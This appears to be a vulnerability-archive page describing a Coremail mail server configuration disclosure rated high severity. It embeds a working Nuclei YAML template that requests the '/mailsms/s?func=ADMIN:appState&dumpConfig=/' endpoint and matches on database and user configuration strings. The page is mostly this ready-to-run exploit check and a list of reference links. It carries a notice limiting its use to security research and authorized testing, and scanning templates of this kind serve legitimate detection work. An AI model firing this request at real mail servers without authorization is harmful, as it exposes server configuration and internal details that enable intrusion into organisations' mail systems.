---
title: 'coremail-config-disclosure: Coremail - Config Discovery'
cve: ''
severity: 高危
type: ''
vendor: ''
product: Coremail
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/exposures/configs/coremail-config-disclosure.yaml
biupoc_url: https://poc.biu.life/ti/XBlRxnQ8H39wqhs5kqMGT4Vcak5WgbaxIkXwI7b3Z0oITwcrRG8BGe5OPNaGTVkGlD8PkQM7Ww7V-bA96iCLDq8KkGRR
references:
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/exposures/configs/coremail-config-disclosure.yaml
- https://beaglesecurity.com/blog/vulnerability/coremail-config-disclosure.html
- https://www.fortiguard.com/encyclopedia/ips/50019
- https://github.com/Osyanina/Coremail-scanner
- https://www.i-monero.com/down/www.0-sec.org/0day/Coremail/1.html
- https://www.buaq.net/go-12730.html
- https://cloud.tencent.com/developer/article/1821371
---

# coremail-config-disclosure: Coremail - Config Discovery

> 数据来源：[BiuPoC](https://poc.biu.life/ti/XBlRxnQ8H39wqhs5kqMGT4Vcak5WgbaxIkXwI7b3Z0oITwcrRG8BGe5OPNaGTVkGlD8PkQM7Ww7V-bA96iCLDq8KkGRR) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Coremail
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Coremail configuration information was discovered.

## PoC

```yaml
id: coremail-config-disclosure

info:
  name: Coremail - Config Discovery
  author: princechaddha
  severity: high
  description: Coremail configuration information was discovered.
  reference:
    - https://www.secpulse.com/archives/107611.html
  metadata:
    max-request: 1
  tags: config,exposure,coremail,vuln

http:
  - method: GET
    path:
      - '{{BaseURL}}/mailsms/s?func=ADMIN:appState&dumpConfig=/'

    matchers-condition: and
    matchers:
      - type: word
        words:
          - "<object name=\"cm_md_db\">"
          - 'containerDefinitions'
          - '<string name="User">coremail</string>'
          - '<string name="EnableCoremailSmtp">'
        condition: or

      - type: status
        status:
          - 200
# digest: 4a0a004730450220655fcf14ffe010e80942abdff6d514d4afa41e64d0d661e567363c794b6e30aa022100e7825074b737a2f966b43dc9d659fbd098cbfe819cd83af85dfa9ac49cbfca9c:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_coremail-config-disclosure-coremail-config-discovery.yaml`](../../pocs/2025/2025_coremail-config-disclosure-coremail-config-discovery.yaml)


## 参考链接

- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/exposures/configs/coremail-config-disclosure.yaml
- https://beaglesecurity.com/blog/vulnerability/coremail-config-disclosure.html
- https://www.fortiguard.com/encyclopedia/ips/50019
- https://github.com/Osyanina/Coremail-scanner
- https://www.i-monero.com/down/www.0-sec.org/0day/Coremail/1.html
- https://www.buaq.net/go-12730.html
- https://cloud.tencent.com/developer/article/1821371
